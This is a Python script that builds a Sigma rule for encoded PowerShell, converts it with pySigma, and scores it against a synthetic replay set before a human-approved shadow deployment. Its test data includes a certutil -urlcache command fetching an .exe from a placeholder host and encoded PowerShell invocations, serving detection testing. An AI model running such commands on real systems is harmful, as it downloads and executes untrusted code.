"""Draft -> validate -> convert -> replay -> gate, with real pySigma.
pip install pysigma pysigma-backend-sqlite pysigma-backend-splunk pysigma-backend-elasticsearch"""
import random, sqlite3
from sigma.collection import SigmaCollection
from sigma.validators.core import validators
from sigma.validation import SigmaValidator
from sigma.backends.sqlite import sqliteBackend
from sigma.backends.splunk import SplunkBackend
from sigma.backends.elasticsearch import LuceneBackend

HEAD = """title: Encoded PowerShell (draft {v})
id: 5f0a3b52-8c1e-4e8d-9a52-0d5f4c1b7a1{v}
status: experimental
logsource: {{category: process_creation, product: windows}}
level: high
detection:
  sel:
    Image|endswith: '\\\\powershell.exe'
    CommandLine|contains: ' -enc'
"""
V1 = HEAD.format(v=1) + "  condition: sel\n"                       # agent's first draft
V2 = HEAD.format(v=2) + "  flt:\n    ParentImage|endswith: '\\\\ccmexec.exe'\n  condition: sel and not flt\n"

random.seed(11)                                                    # synthetic replay set
rnd = lambda: "".join(random.choices("ABCDEFGH", k=80))
P = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
ev  = [(P, "explorer.exe", f"powershell -File backup_{i}.ps1", 0) for i in range(4000)]
ev += [(P, "C:\\Windows\\CCM\\ccmexec.exe", f"powershell -enc {'A'*60}", 0) for _ in range(12)]
ev += [(P, "cmd.exe", f"powershell -nop -enc {rnd()}", 1) for _ in range(45)]
ev += [("C:\\Windows\\System32\\certutil.exe", "cmd.exe", f"certutil -urlcache -f http://x/{i}.exe", 1) for i in range(15)]
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE logs (Image, ParentImage, CommandLine, is_attack)")
db.executemany("INSERT INTO logs VALUES (?,?,?,?)", ev)
n_att = sum(e[3] for e in ev); n_ben = len(ev) - n_att

print(f"replay set: {n_att} attack, {n_ben} benign events")
print("gate: recall >= 0.60 and fp_per_10k <= 25")
for name, text in (("v1", V1), ("v2", V2)):
    rules = SigmaCollection.from_yaml(text)
    issues = SigmaValidator(validators.values()).validate_rules(rules)
    sql = sqliteBackend().convert(rules)[0]
    rows = db.execute(sql.replace("SELECT *", "SELECT is_attack")).fetchall()
    tp = sum(r[0] for r in rows); fp = len(rows) - tp
    rec, fp10k = tp / n_att, fp / n_ben * 10_000
    ok = rec >= 0.60 and fp10k <= 25
    print(f"[{name}] validator issues: {len(issues)}")
    print(f"[{name}] recall={rec:.2f} fp_per_10k={fp10k:.1f}")
    print(f"[{name}]", "SHADOW MODE, human approves" if ok else "REJECT, back to drafter")
print("\nSplunk SPL :", SplunkBackend().convert(SigmaCollection.from_yaml(V2))[0])
print("Lucene (ES):", LuceneBackend().convert(SigmaCollection.from_yaml(V2))[0])
